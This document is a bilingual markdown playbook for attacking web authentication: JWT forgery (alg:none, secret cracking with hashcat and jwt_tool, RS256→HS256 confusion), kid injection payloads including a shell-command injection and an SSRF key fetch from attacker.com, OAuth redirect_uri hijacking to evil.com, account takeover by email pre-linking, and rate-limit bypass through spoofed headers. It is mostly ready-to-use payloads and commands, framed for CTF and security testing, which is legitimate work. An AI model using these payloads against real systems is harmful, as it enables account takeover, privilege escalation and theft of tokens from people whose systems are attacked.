---
title: "Authentication, JWT & OAuth/SSO Security Testing"
domain: web
tags: [auth, authentication, jwt, oauth, sso, oidc, token, session, redirect_uri, kid, jwks, 认证绕过, 令牌安全, 单点登录]
summary: "Testing playbook for JWT signature/algorithm/kid flaws, OAuth redirect_uri and CSRF hijacking, and API token abuse."
---

# Authentication, JWT & OAuth/SSO Security Testing

## Phase 1: 获取和解码 JWT
1. 登录获取 token（检查响应头 Set-Cookie 和响应体 JSON 字段）
2. 确认 JWT 格式：三段 Base64 由 `.` 分隔（Header.Payload.Signature）
3. 使用 jwt_decode 工具或 `echo '<part>' | base64 -d` 手动解码：
   - Header：检查 `alg` 字段（HS256/RS256/none）、`kid`/`jku`/`x5u` 参数
   - Payload：检查 `sub`、`role`、`admin`、`is_admin`、`user_id`、`exp` 等 Claims
   - 记录签名算法、过期时间、关键权限字段
4. 检查 token 是否过期：`exp` 字段转换为 Unix 时间戳对比当前时间
5. 对比不同用户的 JWT，找出权限相关字段的差异

## Phase 2: None Algorithm 攻击
1. 将 Header 中 `alg` 改为 `none`，删除 Signature 部分（保留末尾的 `.`）
2. 重新 Base64 编码 Header 和 Payload，拼接为 `header.payload.`
3. 发送请求，观察服务端是否接受无签名 token
4. 尝试大小写变种绕过：`"none"`, `"None"`, `"NONE"`, `"nOnE"`, `"NoNe"`
5. 某些库只在 alg 为精确 `"none"` 时绕过，需逐个测试
```
原始: eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiYWRtaW4ifQ.SIGNATURE
攻击: eyJhbGciOiJub25lIn0.eyJ1c2VyIjoiYWRtaW4ifQ.
```

## Phase 3: 弱密钥爆破（HS256/HS384/HS512 专用）
1. 手动测试常见弱密钥：`secret`, `password`, `123456`, `key`, `jwt_secret`, `changeme`, `""`（空字符串）
2. 使用 hashcat 离线爆破：`hashcat -m 16500 jwt.txt wordlist.txt`
3. 使用 john：`john jwt.txt --wordlist=wordlist.txt --format=HMAC-SHA256`
4. 轻量工具 c-jwt-cracker：`./jwtcrack <token>`（纯暴力，适合短密钥）
5. jwt_tool 综合工具：`python3 jwt_tool.py <token> -C -d wordlist.txt`
6. 知道密钥后伪造 token：
```python
import jwt; print(jwt.encode({'user':'admin','role':'admin'}, 'SECRET_KEY', algorithm='HS256'))
```
→ **完整爆破工具链和弱密钥模式表** → 下文对应 REF 章节

## Phase 4: Claims 篡改
1. 解码 Payload，列出所有 Claims 字段
2. 修改权限相关字段：`role:user→admin` | `is_admin:false→true` | `user_id:5→1`
3. 尝试添加新字段：`"admin":true`、`"groups":["admin"]`
4. 修改 `exp` 延长 token 有效期（如改为 2099 年时间戳）
5. 使用已知密钥重新签名，替换原 token 发送请求
6. 对比响应确认权限是否提升（检查 HTTP 状态码、响应内容、可访问的端点）

## Phase 5: RS256→HS256 算法混淆
1. 确认服务端使用 RS256（非对称）算法签名
2. 获取公钥：请求 `/api/jwks`、`/.well-known/jwks.json`、`/oauth/jwks`
3. 将 Header 中 `alg` 从 `RS256` 改为 `HS256`
4. 使用 RS256 的公钥作为 HS256 的对称密钥签名 token
5. 发送篡改后的 token，利用服务端用公钥做 HMAC 验证的逻辑漏洞
→ 详细原理和脚本 → 下文对应 REF 章节

## Phase 6: kid 参数注入
1. 检查 JWT Header 中是否存在 `kid`（Key ID）字段
2. SQL 注入：`"kid":"1' UNION SELECT 'my-key' -- "` → 用 `my-key` 签名
3. 路径穿越：`"kid":"../../dev/null"` → 用空文件内容作为密钥签名
4. 命令注入：`"kid":"key|cat /flag.txt"` → 某些实现会执行 shell 命令
5. SSRF：`"kid":"http://attacker.com/key"` → 从攻击者服务器获取密钥
→ 完整 payload → 下文对应 REF 章节

---

## 1. JWT ANATOMY

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VySWQiOjEyMzQsInJvbGUiOiJ1c2VyIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c
└─────────────────────┘ └────────────────────────────┘ └──────────────────────────────────────────┘
         HEADER                     PAYLOAD                           SIGNATURE
```

**Decode in terminal**:
```bash
echo "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9" | base64 -d
# → {"alg":"HS256","typ":"JWT"}

echo "eyJ1c2VySWQiOjEyMzQsInJvbGUiOiJ1c2VyIn0" | base64 -d
# → {"userId":1234,"role":"user"}
```

**Common claim targets** (modify to escalate):
```json
{
  "role": "admin",
  "isAdmin": true,
  "userId": OTHER_USER_ID,
  "email": "victim@target.com",
  "sub": "admin",
  "permissions": ["admin", "write", "delete"],
  "tier": "premium"
}
```

---

## JWT 测试清单

```
□ Decode header + payload (base64 decode each part)
□ Identify algorithm: HS256/RS256/ES256/none
□ Modify payload fields (role, userId, isAdmin) → change signature too
□ Test alg:none → remove signature entirely
□ If RS256: find public key → attempt RS256→HS256 confusion
□ If HS256: brute force with hashcat/rockyou
□ Check kid parameter → try SQL injection + path traversal
□ Check jku/x5u header → redirect to attacker JWKS
□ Test token reuse after logout
□ Test expired token acceptance (exp claim)
□ Check for token in GET params (log leakage) vs header
```

## OAuth 2.0 & SSO Attack Methodology

## Phase 1: 识别 OAuth 流程

点击「第三方登录」，观察重定向 URL 中的 `client_id`, `redirect_uri`, `response_type`, `scope`, `state`。

检查端点：`/.well-known/openid-configuration`, `/oauth/authorize`, `/api/auth/providers`

## Phase 2: redirect_uri 劫持（最常见）

目标：让 code/token 发到攻击者 URL。快速测试：
```
redirect_uri=https://target.com/callback/../evil
redirect_uri=https://evil.target.com/callback
redirect_uri=https://target.com/callback?next=https://evil.com
redirect_uri=https://evil.com/steal
```
→ 完整 payload 列表 → 下文对应 REF 章节

## Phase 3: state 缺失 → CSRF 攻击

无 `state` 参数时：攻击者获取 code → 构造 callback 链接 → 诱导受害者点击 → 账户绑定攻击者第三方账户

## Phase 4: Token 泄露

- **Referer 泄露**：回调页含外部资源 → token 通过 Referer 头外泄
- **Implicit Flow**：`response_type=token` → access_token 在 URL fragment
- **日志**：code 在 URL query，可能被记录

## Phase 5: 其他攻击面

- Scope 提升：`scope=openid profile email admin`
- client_secret 泄露：检查 JS 源码/GitHub/配置文件
- 账户接管：邮箱匹配合并 → 下文对应 REF 章节

## Phase 6: CTF 与账户接管

### 6.1 CTF 中的 OAuth
- 重点考察 redirect_uri 绕过，Flag 在管理员 token 或高权限 scope API 中

### 6.2 账户接管 — 邮箱预关联攻击
1. 攻击者注册 `attacker@target.com`（后缀匹配利用）
2. 在第三方平台修改邮箱为受害者邮箱
3. 受害者 OAuth 登录时自动关联到已有账户（邮箱匹配）
4. 关键：检查目标是否验证邮箱（绕过邮箱验证）

---

## API Token Abuse & Rate Limit Bypasses

## 1. TOKEN TRIAGE

Inspect:

- `alg`, `kid`, `jku`, `x5u`
- role, org, tenant, scope, or privilege claims
- issuer and audience mismatches
- reuse of mobile and web tokens across products

## 2. QUICK ATTACK PICKS

| Pattern | First Test |
|---|---|
| `alg:none` acceptance | unsigned token with trailing dot |
| RS256 confusion | switch to HS256 using public key as secret |
| `kid` lookup trust | path traversal or injection in `kid` |
| remote key fetch trust | attacker-controlled `jku` or `x5u` |
| weak secret | offline crack with targeted wordlists |

## 3. HIDDEN FIELDS AND BATCH ABUSE

### Mass assignment field picks

```text
role
isAdmin
admin
verified
plan
tier
permissions
org
owner
```

### Rate limit and batch abuse picks

```text
X-Forwarded-For: 1.2.3.4
X-Real-IP: 5.6.7.8
Forwarded: for=9.9.9.9
```

GraphQL or JSON batch abuse candidates:

- arrays of login mutations
- bulk object fetches with varying IDs
- repeated password reset or verification calls in one request

## 4. RATE LIMIT BYPASS FAMILIES

```text
X-Forwarded-For
X-Real-IP
Forwarded
User-Agent rotation
Path case / slash variants
```
